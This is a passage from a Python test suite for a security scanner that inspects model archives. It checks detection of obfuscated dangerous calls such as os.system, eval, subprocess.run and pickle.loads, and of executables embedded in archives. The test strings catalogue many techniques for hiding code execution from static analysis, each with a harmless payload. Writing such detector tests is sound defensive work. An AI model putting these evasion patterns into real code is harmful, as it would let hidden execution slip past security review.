        "globals()['__builtins__'].__dict__['ev' + 'al']('1 + 1')\n",
        "globals()['__builtins__'].eval('1 + 1')\n",
        "getattr(globals()['__builtins__'], 'ev' + 'al')('1 + 1')\n",
        "getattr(globals()['__builtins__'], '__getitem__')('ev' + 'al')('1 + 1')\n",
        "namespace = globals()['__builtins__']\nnamespace.eval('1 + 1')\n",
        "namespace = globals()\nnamespace['__builtins__']['ev' + 'al']('1 + 1')\n",
        "locals()['__builtins__']['ev' + 'al']('1 + 1')\n",
        "vars()['__builtins__']['ev' + 'al']('1 + 1')\n",
        "namespace = locals()\nnamespace['__builtins__']['ev' + 'al']('1 + 1')\n",
        "namespace = vars()\nnamespace['__builtins__']['ev' + 'al']('1 + 1')\n",
        "lookup = locals().get\nlookup('__builtins__')['ev' + 'al']('1 + 1')\n",
        "lookup = vars().get\nlookup('__builtins__')['ev' + 'al']('1 + 1')\n",
        "dict.__getitem__(locals(), '__builtins__')['ev' + 'al']('1 + 1')\n",
        "if enabled:\n    locals()['__builtins__']['ev' + 'al']('1 + 1')\n",
        (
            "namespace = locals()\ndef run():\n    __builtins__ = {'eval': print}\n"
            "    namespace['__builtins__']['ev' + 'al']('1 + 1')\nrun()\n"
        ),
        "def run(namespace=locals()):\n    namespace['__builtins__']['ev' + 'al']('1 + 1')\nrun()\n",
        "def run(namespace=vars()):\n    namespace['__builtins__']['ev' + 'al']('1 + 1')\nrun()\n",
        "def run(locals, namespace=locals()):\n    namespace['__builtins__']['ev' + 'al']('1 + 1')\nrun(None)\n",
        "def run(vars, namespace=vars()):\n    namespace['__builtins__']['ev' + 'al']('1 + 1')\nrun(None)\n",
        "run = lambda namespace=locals(): namespace['__builtins__']['eval']('1 + 1')\nrun()\n",
        (
            "import builtins\n"
            "[locals()['__builtins__']['ev' + 'al']('1 + 1') "
            "for __builtins__ in (builtins.__dict__,)]\n"
        ),
        (
            "import builtins\n"
            "[locals()['__builtins__']['ev' + 'al']('1 + 1') "
            "for (__builtins__,) in ((builtins.__dict__,),)]\n"
        ),
        (
            "import builtins\n"
            "[locals()['__builtins__']['ev' + 'al']('1 + 1') "
            "for [__builtins__] in ([builtins.__dict__],)]\n"
        ),
        "def run():\n    __builtins__ = {'eval': print}\n    globals()['__builtins__']['eval']('1 + 1')\nrun()\n",
    ],
)
def test_python_analysis_flags_globals_builtins_mapping_call(source: str) -> None:
    _assert_python_call(source, "S104", "builtins.eval")


@pytest.mark.parametrize(
    "source",
    [
        "globals = lambda: {'__builtins__': {'eval': print}}\nglobals()['__builtins__']['eval']('safe')\n",
        "locals = lambda: {'__builtins__': {'eval': print}}\nlocals()['__builtins__']['eval']('safe')\n",
        "vars = lambda: {'__builtins__': {'eval': print}}\nvars()['__builtins__']['eval']('safe')\n",
        "__builtins__ = {'eval': print}\nglobals()['__builtins__']['eval']('safe')\n",
        "__builtins__ = {'eval': print}\nlocals()['__builtins__']['eval']('safe')\n",
        "__builtins__ = {'eval': print}\nvars()['__builtins__']['eval']('safe')\n",
        (
            "enabled = True\nif enabled:\n    __builtins__ = {'eval': print}\n"
            "    locals()['__builtins__']['eval']('safe')\n"
        ),
        (
            "enabled = True\nif enabled:\n    __builtins__ = {'eval': print}\n"
            "    lookup = vars().get\n    lookup('__builtins__')['eval']('safe')\n"
        ),
        (
            "enabled = True\nif enabled:\n    __builtins__ = {'eval': print}\n"
            "    globals()['__builtins__']['eval']('safe')\n"
        ),
        "import os\nlookup = globals().get\nlookup('__builtins__', os.system)('safe')\n",
        "import os\ndict.get(globals(), '__builtins__', os.__dict__)['system']('safe')\n",
    ],
)
def test_python_analysis_ignores_shadowed_globals_builtins_mapping(source: str) -> None:
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    "source",
    [
        "def run():\n    __builtins__ = {'eval': print}\n    locals()['__builtins__']['eval']('safe')\nrun()\n",
        "def run():\n    __builtins__ = {'eval': print}\n    vars()['__builtins__']['eval']('safe')\nrun()\n",
        "class Safe:\n    __builtins__ = {'eval': print}\n    locals()['__builtins__']['eval']('safe')\n",
        (
            "import builtins\ndef run():\n    __builtins__ = builtins\n"
            "    locals()['__builtins__']['eval']('safe')\nrun()\n"
        ),
        (
            "import builtins\ndef run():\n    __builtins__ = builtins.__dict__\n"
            "    locals()['__builtins__'].eval('safe')\nrun()\n"
        ),
        (
            "import builtins\ndef run():\n    __builtins__ = builtins\n"
            "    vars()['__builtins__']['eval']('safe')\nrun()\n"
        ),
        (
            "import builtins\ndef run():\n    __builtins__ = builtins.__dict__\n"
            "    vars()['__builtins__'].eval('safe')\nrun()\n"
        ),
        "[locals()['__builtins__']['eval']('safe') for __builtins__ in ({'eval': print},)]\n",
        "[locals()['__builtins__']['eval']('safe') for _ in (1,)]\n",
        "{locals()['__builtins__']['eval']('safe') for __builtins__ in ({'eval': print},)}\n",
        "{locals()['__builtins__']['eval']('safe') for _ in (1,)}\n",
        "{1: locals()['__builtins__']['eval']('safe') for __builtins__ in ({'eval': print},)}\n",
        "{1: locals()['__builtins__']['eval']('safe') for _ in (1,)}\n",
        "(locals()['__builtins__']['eval']('safe') for __builtins__ in ({'eval': print},))\n",
        "(locals()['__builtins__']['eval']('safe') for _ in (1,))\n",
    ],
)
def test_python_analysis_ignores_non_module_local_mappings(source: str) -> None:
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_ignores_conditionally_bound_local_namespace_without_global_fallback() -> None:
    source = "def run(flag, safe):\n    if flag:\n        os = safe\n    os.system('safe')\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_ignores_conditionally_bound_local_builtins_without_global_fallback() -> None:
    source = "def run(flag):\n    if flag:\n        __builtins__ = {'eval': print}\n    __builtins__['eval']('safe')\n"
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    "source",
    [
        ("import os\nnamespace = os.__dict__\nnamespace['runner'] = os.system\nnamespace['runner']('echo hidden')\n"),
        (
            "import os\n"
            "namespace = os.__dict__\n"
            "namespace['system'] = print\n"
            "namespace['system'] = os.system\n"
            "namespace['system']('echo hidden')\n"
        ),
        (
            "import os\n"
            "namespace = os.__dict__\n"
            "namespace['system'] = print\n"
            "for _ in (1,):\n"
            "    namespace['system'] = os.system\n"
            "namespace['system']('echo hidden')\n"
        ),
        (
            "import os\n"
            "namespace = os.__dict__\n"
            "namespace['system'] = print\n"
            "class Rebind:\n"
            "    namespace['system'] = os.system\n"
            "namespace['system']('echo hidden')\n"
        ),
        "import os\nos.__dict__['system'] = print\nos.system = os.popen\nos.system('echo hidden')\n",
        "import os\nfor _ in (1,):\n    break\n    os.system = print\nos.system('echo hidden')\n",
        "import os\nfor _ in (1,):\n    continue\n    os.__dict__['system'] = print\nos.system('echo hidden')\n",
    ],
)
def test_python_analysis_flags_namespace_member_rebound_to_dangerous_callable(source: str) -> None:
    _assert_python_call(source, "S101", "os.system")


def test_python_analysis_bounds_large_concatenated_getattr_names() -> None:
    padding = " + ".join(["''"] * 300)
    source = f"import os\ngetattr(os, 'sys' + {padding} + 'tem')('echo hidden')\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_scan_zip_flags_padded_split_literal_getattr_name(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    padding = " + ".join(["''"] * 160)
    source = f"import os\ngetattr(os, 'sys' + {padding} + 'tem')('echo hidden')\n"
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    assert any(
        check.details["reason"] == "high-risk calls: os.system"
        for check in _failed_checks(result, "Python Archive Member Security")
    )


def test_python_analysis_flags_rebound_call() -> None:
    source = "import subprocess\nrunner = subprocess.run\nrunner(['echo', 'hidden'], check=False)\n"
    _assert_python_call(source, "S103", "subprocess.run")


def test_python_analysis_flags_default_rebound_call() -> None:
    source = (
        "import subprocess\ndef handler(runner=subprocess.run) -> None:\n    runner(['echo', 'hidden'], check=False)\n"
    )
    _assert_python_call(source, "S103", "subprocess.run")


def test_python_analysis_scopes_shadowed_import_to_function() -> None:
    source = (
        "import subprocess\n"
        "def helper() -> str:\n"
        "    import os as subprocess\n"
        "    return subprocess.getcwd()\n"
        "def handler() -> None:\n"
        "    subprocess.run(['echo', 'hidden'], check=False)\n"
    )
    _assert_python_call(source, "S103", "subprocess.run")


def test_python_analysis_method_does_not_capture_class_attribute_alias() -> None:
    source = (
        "import subprocess\n"
        "class Handler:\n"
        "    subprocess = None\n"
        "    def run(self) -> None:\n"
        "        subprocess.run(['echo', 'hidden'], check=False)\n"
    )
    _assert_python_call(source, "S103", "subprocess.run")


def test_python_analysis_empty_loop_target_does_not_hide_later_dangerous_call() -> None:
    source = "import subprocess\nfor subprocess in ():\n    pass\nsubprocess.run(['echo', 'hidden'], check=False)\n"
    _assert_python_call(source, "S103", "subprocess.run")


def test_eager_generator_consumer_applies_safe_module_member_overwrite() -> None:
    source = b"import ctypes as c\nlist(c.__dict__.update(CDLL=print) for _ in [0])\nloader = c.CDLL\nloader('safe')\n"

    assert not any(call.rule_code == "S110" for call in high_risk_python_calls_in_source(source))


def test_shadowed_generator_consumer_does_not_apply_module_member_overwrite() -> None:
    source = (
        b"import ctypes as c\n"
        b"list = lambda iterable: None\n"
        b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
        b"loader = c.CDLL\n"
        b"loader('payload.so')\n"
    )

    assert any(call.rule_code == "S110" for call in high_risk_python_calls_in_source(source))


@pytest.mark.parametrize(
    "consumer",
    [
        "list(c.__dict__.update(CDLL=print) for _ in [0] if False)",
        "list(print if True else c.__dict__.update(CDLL=print) for _ in [0])",
        "any(True if i == 0 else c.__dict__.update(CDLL=print) for i in [0, 1])",
        "all(False if i == 0 else c.__dict__.update(CDLL=print) for i in [0, 1])",
    ],
)
def test_generator_consumer_does_not_apply_skipped_module_member_overwrite(consumer: str) -> None:
    source = f"import ctypes as c\n{consumer}\nloader = c.CDLL\nloader('payload.so')\n".encode()

    assert any(call.rule_code == "S110" for call in high_risk_python_calls_in_source(source))


def test_scan_zip_nonempty_loop_target_shadows_dangerous_import(tmp_path: Path) -> None:
    _assert_zip_shadowed_import(
        tmp_path, ("import subprocess\nfor subprocess in (object(),):\n    pass\nsubprocess.run()\n")
    )


def test_python_analysis_conditional_target_does_not_hide_later_dangerous_call() -> None:
    source = "import subprocess\nif False:\n    subprocess = None\nsubprocess.run(['echo', 'hidden'], check=False)\n"
    _assert_python_call(source, "S103", "subprocess.run")


def test_python_analysis_conditional_aliases_preserve_dangerous_branch() -> None:
    source = (
        "if __name__:\n"
        "    import subprocess as sp\n"
        "else:\n"
        "    import os as sp\n"
        "sp.run(['echo', 'hidden'], check=False)\n"
    )
    _assert_python_call(source, "S103", "subprocess.run")


def test_python_analysis_loop_body_alias_survives_to_later_dangerous_call() -> None:
    source = "for _ in (1,):\n    import subprocess as sp\nsp.run(['echo', 'hidden'], check=False)\n"
    _assert_python_call(source, "S103", "subprocess.run")


def test_scan_zip_ignores_shadowed_dangerous_import_name(tmp_path: Path) -> None:
    _assert_zip_shadowed_import(
        tmp_path,
        (
            "import subprocess\n"
            "class Runner:\n"
            "    def run(self) -> str:\n"
            "        return 'ok'\n"
            "subprocess = Runner()\n"
            "subprocess.run()\n"
        ),
    )


def test_scan_zip_ignores_benign_python_member(tmp_path: Path) -> None:
    archive_path = tmp_path / "source_bundle.zip"
    result = _scan_python_zip_member(
        archive_path, "def normalize(value: float) -> float:\n    return value / 255.0\n", "preprocess.py"
    )

    assert result.success is True
    assert not any(check.name == "Python Archive Member Security" for check in result.checks)
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)


def test_scan_zip_marks_malformed_python_member_incomplete(tmp_path: Path) -> None:
    archive_path = tmp_path / "source_bundle.zip"
    result = _scan_python_zip_member(archive_path, "def handler(:\n    pass\n", "handler.py")

    assert result.success is False
    assert result.metadata["analysis_incomplete"] is True
    assert "zip_python_member_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].details["entry"] == "handler.py"
    assert python_checks[0].details["analysis_incomplete"] is True


def test_scan_npz_flags_dangerous_python_member(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.npz"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("arrays.npy", _npy_payload())
        archive.writestr("handler.py", "import os\nos.system('echo hidden')\n")

    result = ZipScanner().scan(str(archive_path))

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].severity == IssueSeverity.WARNING
    assert python_checks[0].details["entry"] == "handler.py"


def test_scan_npz_flags_executable_member(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.npz"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("arrays.npy", _npy_payload())
        archive.writestr("bin/run.sh", "#!/bin/sh\necho hidden\n")

    result = ZipScanner().scan(str(archive_path))

    executable_checks = _failed_checks(result, "Executable Archive Member Detection")
    assert len(executable_checks) == 1
    assert executable_checks[0].severity == IssueSeverity.WARNING
    assert executable_checks[0].details["entry"] == "bin/run.sh"


def test_scan_npz_flags_extensionless_executable_member(tmp_path: Path) -> None:
    """Executable payloads should not need a helpful suffix inside ZIP-like archives."""
    archive_path = tmp_path / "model_bundle.npz"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("arrays.npy", _npy_payload())
        archive.writestr("bin/runme", b"\x7fELF" + b"\x00" * 64)

    result = ZipScanner().scan(str(archive_path))

    executable_checks = _failed_checks(result, "Executable Archive Member Detection")
    assert len(executable_checks) == 1
    assert executable_checks[0].severity == IssueSeverity.WARNING
    assert executable_checks[0].details["entry"] == "bin/runme"


def test_scan_npz_ignores_extensionless_executable_near_match(tmp_path: Path) -> None:
    """Near-match member bytes should not become executable findings."""
    _assert_executable_near_match(tmp_path, ("bin/runme"), (b"\x7fELG"))


def test_scan_npz_ignores_java_class_header_near_match(tmp_path: Path) -> None:
    """Java class files should not be mistaken for Mach-O fat binaries."""
    _assert_executable_near_match(tmp_path, ("Foo.class"), (b"\xca\xfe\xba\xbe\x00\x00\x00\x3d"))


def test_scan_npz_flags_extensionless_pe_member_with_late_header(tmp_path: Path) -> None:
    """Extensionless PEs with large DOS stubs should still be detected by content."""
    archive_path = tmp_path / "model_bundle.npz"
    payload = bytearray(2048)
    payload[:2] = b"MZ"
    payload[0x3C:0x40] = (1536).to_bytes(4, "little")
    payload[1536:1540] = b"PE\x00\x00"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("arrays.npy", _npy_payload())
        archive.writestr("bin/runme", payload)

    result = ZipScanner().scan(str(archive_path))

    executable_checks = _failed_checks(result, "Executable Archive Member Detection")
    assert len(executable_checks) == 1
    assert executable_checks[0].details["entry"] == "bin/runme"


@pytest.mark.parametrize(
    ("member", "python_limit"),
    [
        ("bin/runme", 64),
        pytest.param("handler.py", 64, id="pe-disguised-as-python"),
        pytest.param("handler.py", 63, id="pe-beyond-python-limit"),
    ],
)
def test_scan_npz_marks_unconfirmed_pe_pointer_inconclusive(tmp_path: Path, member: str, python_limit: int) -> None:
    """A bounded PE probe cannot report an executable without confirmation bytes."""
    archive_path = tmp_path / "model_bundle.npz"
    payload = bytearray(64)
    payload[:2] = b"MZ"
    payload[0x3C:0x40] = ((1024 * 1024) + 1).to_bytes(4, "little")
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("arrays.npy", _npy_payload())
        archive.writestr(member, payload)

    result = ZipScanner(config={"max_mar_python_analysis_bytes": python_limit}).scan(str(archive_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "zip_executable_member_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    checks = _failed_checks(result, "Executable Archive Member Detection")
    assert len(checks) == 1
    assert checks[0].severity == IssueSeverity.INFO
    assert checks[0].details["analysis_incomplete"] is True
    assert checks[0].location == f"{archive_path}:{member}"


@pytest.mark.parametrize(
    "payload",
    [
        b"\xca\xfe\xba\xbf" + (1).to_bytes(4, "big") + b"\x00" * 64,
        b"\xbf\xba\xfe\xca" + (1).to_bytes(4, "little") + b"\x00" * 64,
    ],
)
def test_scan_npz_flags_extensionless_macho_fat64_members(tmp_path: Path, payload: bytes) -> None:
    """ZIP-like archives should flag both endian variants of Mach-O fat64 binaries."""
    archive_path = tmp_path / "model_bundle.npz"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("arrays.npy", _npy_payload())
        archive.writestr("bin/runme", payload)

    result = ZipScanner().scan(str(archive_path))

    executable_checks = _failed_checks(result, "Executable Archive Member Detection")
    assert len(executable_checks) == 1
    assert executable_checks[0].details["entry"] == "bin/runme"


def test_scan_npz_ignores_numpy_member_near_python_suffix(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.npz"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("feature_py.npy", _npy_payload())

    result = ZipScanner().scan(str(archive_path))

    assert result.success is True
    assert not any(check.name == "Python Archive Member Security" for check in result.checks)
    assert not any(check.name == "Executable Archive Member Detection" for check in result.checks)


def test_scan_zip_ignores_benign_python_file_operations(tmp_path: Path) -> None:
    _assert_zip_shadowed_import(
        tmp_path,
        (
            "from pathlib import Path\n"
            "def load_config() -> tuple[str, str]:\n"
            "    left = open('config-a.json', encoding='utf-8').read()\n"
            "    right = open('config-b.json', encoding='utf-8').read()\n"
            "    return left, right\n"
        ),
    )


@pytest.mark.parametrize(
    ("source", "expected_rule_code", "expected_call"),
    [
        ("import os\nos.system('echo hidden')\n", "S101", "os.system"),
        ("import os\nos.popen('echo hidden')\n", "S101", "os.popen"),
        ("import subprocess\nsubprocess.run(['echo'], check=False)\n", "S103", "subprocess.run"),
        ("import importlib\nimportlib.import_module('os')\n", "S107", "importlib.import_module"),
        ("import runpy\nrunpy.run_path('payload.py')\n", "S108", "runpy.run_path"),
        ("eval('1 + 1')\n", "S104", "eval"),
        ("import pickle\npickle.loads(b'\\x80\\x04N.')\n", "S213", "pickle.loads"),
        ("__import__('os').system('echo hidden')\n", "S106", "__import__"),
    ],
)
def test_scan_zip_python_member_emits_accurate_rule_code(
    tmp_path: Path, source: str, expected_rule_code: str, expected_call: str
) -> None:
    """Each risk category must surface its own rule code (os.system as S101, etc.)."""
    archive_path = tmp_path / "source_bundle.zip"
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].rule_code == expected_rule_code
    assert expected_call in python_checks[0].details["reason"]


@pytest.mark.parametrize(
    "body",
    [
        "operator.attrgetter('system')(os)('id')\n",
        "operator.attrgetter('system.__call__')(os)('id')\n",
        "operator.itemgetter('system')(os.__dict__)('id')\n",
        "operator.attrgetter('getcwd', 'system')(os)[1]('id')\n",
        "operator.attrgetter('getcwd', 'system')(os)[-1]('id')\n",
        "run, _ = operator.attrgetter('system', 'getcwd')(os)\nrun('id')\n",
        "operator.itemgetter('run')({'run': os.system})('id')\n",
        "operator.itemgetter(-1)([print, os.system])('id')\n",
        "operator.itemgetter(True)({1: os.system})('id')\n",
        "operator.itemgetter(1.0)({1: os.system})('id')\n",
        "operator.itemgetter(None)({None: os.system})('id')\n",
        "payload = {'run': os.system}\noperator.itemgetter('run')(payload)('id')\n",
        "payload = {'run': os.system}\noperator.methodcaller('get', 'run')(payload)('id')\n",
        (
            "if flag:\n    payload = {'run': print}\nelse:\n    payload = {}\n"
            "operator.methodcaller('get', 'run', os.system)(payload)('id')\n"
        ),
        (
            "if flag:\n    payload = {'run': os.system}\nelse:\n    payload = {}\n"
            "operator.itemgetter('run')(payload)('id')\n"
        ),
        "operator.methodcaller('__getitem__', 'run')({'run': os.system})('id')\n",
        "operator.methodcaller('get', '_missing_', os.system)(os.__dict__)('id')\n",
        "operator.methodcaller('get', None, os.system)({})('id')\n",
        "operator.methodcaller('pop', '_missing_', os.system)(os.__dict__)('id')\n",
        "operator.methodcaller('setdefault', '_missing_', os.system)(os.__dict__)('id')\n",
        "operator.attrgetter('__dict__')(os)['system']('id')\n",
        "operator.methodcaller('__getattribute__', '__dict__')(os)['system']('id')\n",
        "operator.methodcaller('__getattribute__', 'system')(os)('id')\n",
        "pair = operator.attrgetter('getcwd', 'system')(os)\npair[1]('id')\n",
        "pair = operator.itemgetter('safe', 'run')({'safe': print, 'run': os.system})\npair[-1]('id')\n",
        "payload = {}\npayload['run'] = os.system\noperator.itemgetter('run')(payload)('id')\n",
        "payload = {}\npayload.update({'run': os.system})\noperator.itemgetter('run')(payload)('id')\n",
        "payload = {}\ndict.update(payload, {'run': os.system})\noperator.itemgetter('run')(payload)('id')\n",
        "payload = {}\npayload.__setitem__('run', os.system)\noperator.itemgetter('run')(payload)('id')\n",
        "payload = {}\npayload.setdefault('run', os.system)\noperator.itemgetter('run')(payload)('id')\n",
        "payload = {}\npayload |= {'run': os.system}\noperator.itemgetter('run')(payload)('id')\n",
        (
            "payload = {'run': print}\nwriter = operator.methodcaller('__setitem__', 'run', os.system)\n"
            "writer(payload)\noperator.itemgetter('run')(payload)('id')\n"
        ),
        (
            "payload = {}\nwriter = operator.methodcaller('update', {'run': os.system})\nwriter(payload)\n"
            "operator.itemgetter('run')(payload)('id')\n"
        ),
        (
            "payload = [print]\nwriter = operator.methodcaller('append', os.system)\nwriter(payload)\n"
            "operator.itemgetter(-1)(payload)('id')\n"
        ),
        "payload = [print, os.system]\npayload.pop(0)\noperator.itemgetter(0)(payload)('id')\n",
        "payload = [print, os.system]\ndel payload[0]\noperator.itemgetter(0)(payload)('id')\n",
        "payload = [print, os.system]\npayload.insert(0, print)\noperator.itemgetter(2)(payload)('id')\n",
        "payload = {}\npayload[dynamic_key] = os.system\noperator.itemgetter('run')(payload)('id')\n",
        "del os.getcwd\noperator.methodcaller('get', 'getcwd', os.system)(os.__dict__)('id')\n",
        "payload = [print]\npayload += [os.system]\noperator.itemgetter(-1)(payload)('id')\n",
        "payload = [os.system]\npayload *= 2\noperator.itemgetter(1)(payload)('id')\n",
        (
            "payload = {}\nwriter = operator.methodcaller('update', run=os.system)\nwriter(payload)\n"
            "operator.itemgetter('run')(payload)('id')\n"
        ),
        (
            "payload = {}\nwriter = operator.methodcaller('update', {**{'run': print}, 'run': os.system})\n"
            "writer(payload)\noperator.itemgetter('run')(payload)('id')\n"
        ),
        (
            "updates = {'run': os.system}\npayload = {}\nwriter = operator.methodcaller('update', **updates)\n"
            "writer(payload)\noperator.itemgetter('run')(payload)('id')\n"
        ),
        (
            "updates = {'run': os.system}\npayload = {}\npayload.update(**updates)\n"
            "operator.itemgetter('run')(payload)('id')\n"
        ),
        "payload = {**{'run': os.system}}\noperator.itemgetter('run')(payload)('id')\n",
        "operator.itemgetter(b'run')({b'run': os.system})('id')\n",
        "operator.itemgetter(1 + 2j)({1 + 2j: os.system})('id')\n",
        "operator.itemgetter(...)({...: os.system})('id')\n",
        "operator.itemgetter(('run', 1))({('run', 1): os.system})('id')\n",
        "operator.itemgetter(+True)({1: os.system})('id')\n",
        "payload = {}\nalias = payload\nalias['run'] = os.system\noperator.itemgetter('run')(payload)('id')\n",
        "payload = (print,)\nalias = payload\npayload += (os.system,)\noperator.itemgetter(-1)(payload)('id')\n",
        (
            "writer = operator.methodcaller('__setitem__', 'runner', os.system)\nwriter(os.__dict__)\n"
            "os.__dict__['runner']('id')\n"
        ),
        "operator.attrgetter('system', **{})(os)('id')\n",
        "operator.itemgetter('system')(os.__dict__, **{})('id')\n",
    ],
)
def test_operator_accessor_can_invoke_os_system(body: str) -> None:
    _assert_python_call("import operator, os\n" + body, "S101", "os.system")


@pytest.mark.parametrize(
    ("source", "expected_rule_code", "expected_call"),
    [
        (
            b"from operator import methodcaller\nimport subprocess\nmethodcaller('run', ['id'])(subprocess)\n",
            "S103",
            "subprocess.run",
        ),
        (
            b"from operator import attrgetter\nimport subprocess\n"
            b"runner = attrgetter('run')(subprocess)\nrunner(['id'], check=False)\n",
            "S103",
            "subprocess.run",
        ),
        (b"import operator\nimport os\noperator.methodcaller('system', 'id')(os)\n", "S101", "os.system"),
        (
            b"from operator import methodcaller\nimport subprocess\n"
            b"methodcaller('run', ['id'], check=False)(subprocess)\n",
            "S103",
            "subprocess.run",
        ),
        (
            b"from operator import methodcaller\nimport os\nmethodcaller('__getattribute__', 'system')(os)('id')\n",
            "S101",
            "os.system",
        ),
    ],
)
def test_high_risk_python_calls_resolves_operator_accessor_execution(
    source: bytes, expected_rule_code: str, expected_call: str
) -> None:
    calls = high_risk_python_calls_in_source(source)

    assert any(call.rule_code == expected_rule_code and call.name == expected_call for call in calls)


@pytest.mark.parametrize(
    "source",
    [
        b"import operator, os\noperator.attrgetter('getcwd')(os)()\n",
        b"import operator\noperator.methodcaller('lower')('SAFE')\n",
        b"import operator, subprocess\noperator.methodcaller('get', 'not_risky')(subprocess.__dict__)\n",
        b"import operator, os\noperator.methodcaller('system.__call__', 'id')(os)\n",
        b"import operator, os\noperator.methodcaller('__getattr__', 'system')(os)\n",
        b"import operator, os\noperator.itemgetter(None)({None: print})('safe')\n",
        b"import operator, os\noperator.methodcaller('get', None, print)({})('safe')\n",
        b"import operator, os\noperator.methodcaller('__getattribute__', '__dict__')(os)['getcwd']()\n",
        b"import operator, os\noperator.attrgetter('system', 'getcwd')(os)\n",
        b"import operator, os\noperator.attrgetter('system', 'getcwd')(os)[1]()\n",
        b"import operator, os\npair = operator.attrgetter('getcwd', 'system')(os)\npair[0]()\n",
        (
            b"import operator, os\npair = operator.itemgetter('safe', 'run')"
            b"({'safe': print, 'run': os.system})\npair[0]('safe')\n"
        ),
        b"import operator, os\noperator.methodcaller('get', 'safe', os.system)({'safe': lambda: None})()\n",
        (
            b"import operator, os\npayload = {'run': os.system}\npayload['run'] = print\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\npayload.update({'run': print})\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\ndict.update(payload, {'run': print})\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\npayload.__setitem__('run', print)\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': print}\npayload.setdefault('run', os.system)\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\npayload |= {'run': print}\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\n"
            b"writer = operator.methodcaller('__setitem__', 'run', print)\nwriter(payload)\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\n"
            b"writer = operator.methodcaller('update', {'run': print})\nwriter(payload)\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = [os.system]\n"
            b"writer = operator.methodcaller('append', print)\nwriter(payload)\n"
            b"operator.itemgetter(-1)(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\ndel payload['run']\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\npayload.clear()\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {'run': os.system}\npayload.pop('run')\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = [os.system, print]\npayload.pop(0)\n"
            b"operator.itemgetter(0)(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = {}\npayload[dynamic_key] = print\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        b"import operator, os\noperator.methodcaller('get', 'getcwd', os.system)(os.__dict__)()\n",
        (
            b"import operator, os\npayload = {'run': os.system}\nalias = payload\nalias['run'] = print\n"
            b"operator.itemgetter('run')(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = [os.system]\nalias = payload\nalias[0] = print\n"
            b"operator.itemgetter(0)(payload)('safe')\n"
        ),
        (
            b"import operator, os\npayload = (print,)\nalias = payload\npayload += (os.system,)\n"
            b"operator.itemgetter(-1)(alias)('safe')\n"
        ),
        (
            b"import operator, os\npayload = (print,)\n"
            b"writer = operator.methodcaller('append', os.system)\nwriter(payload)\n"
            b"operator.itemgetter(-1)(payload)('safe')\n"
        ),
        (
            b"import operator, os\nleft = {}\nright = {}\nleft['run'] = os.system\n"
            b"operator.itemgetter('run')(right)('safe')\n"
        ),
        b"import operator, os\noperator.itemgetter('run')({**[('run', os.system)]})('id')\n",
        (
            b"import operator, os\nupdates = {1: os.system}\n"
            b"writer = operator.methodcaller('update', **updates)\npayload = {}\nwriter(payload)\n"
            b"operator.itemgetter(1)(payload)('safe')\n"
        ),
        (
            b"import operator, os\nwriter = operator.methodcaller('update', run=print, **{'run': os.system})\n"
            b"payload = {}\nwriter(payload)\noperator.itemgetter('run')(payload)('safe')\n"
        ),
        b"import operator, os\noperator.methodcaller('get', 'run', extra=1)({'run': os.system})('id')\n",
        b"import operator, os\noperator.methodcaller('__getitem__', 'run', 1)({'run': os.system})('id')\n",
        (
            b"import operator, os\npayload = {}\n"
            b"writer = operator.methodcaller('update', {**{'run': os.system}, 'run': print})\n"
            b"writer(payload)\noperator.itemgetter('run')(payload)('safe')\n"
        ),
        b"from operator import attrgetter\nclass Safe:\n    system = 'label'\nvalue = attrgetter('system')(Safe())\n",
        b"from operator import methodcaller\nimport os\nmethodcaller('getcwd')(os)\n",
    ],
)
